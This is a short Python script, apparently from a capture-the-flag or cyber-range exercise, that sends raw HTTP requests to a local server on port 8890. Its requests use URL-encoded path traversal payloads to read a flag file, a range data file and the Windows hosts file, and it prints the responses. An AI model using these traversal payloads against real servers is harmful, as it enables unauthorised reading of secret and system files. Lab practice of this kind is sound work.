import socket

def raw(path):
    s = socket.create_connection(("127.0.0.1", 8890), timeout=8)
    req = "GET %s HTTP/1.1\r\nHost: 127.0.0.1:8890\r\nConnection: close\r\n\r\n" % path
    s.sendall(req.encode())
    data = b""
    while True:
        b = s.recv(4096)
        if not b:
            break
        data += b
    s.close()
    return req, data

for p in [
    "/media/logo.txt",
    "/media/%2e%2e%2fsecret%2fflag.txt",
    "/media/..%2f..%2f..%2f..%2fdata%2frange_level.txt",
    "/media/C%3A%5CWindows%5CSystem32%5Cdrivers%5Cetc%5Chosts",
]:
    req, resp = raw(p)
    print("=" * 70)
    print(">>> REQUEST:")
    print(req)
    print("<<< RESPONSE:")
    print(resp.decode("utf-8", "replace"))
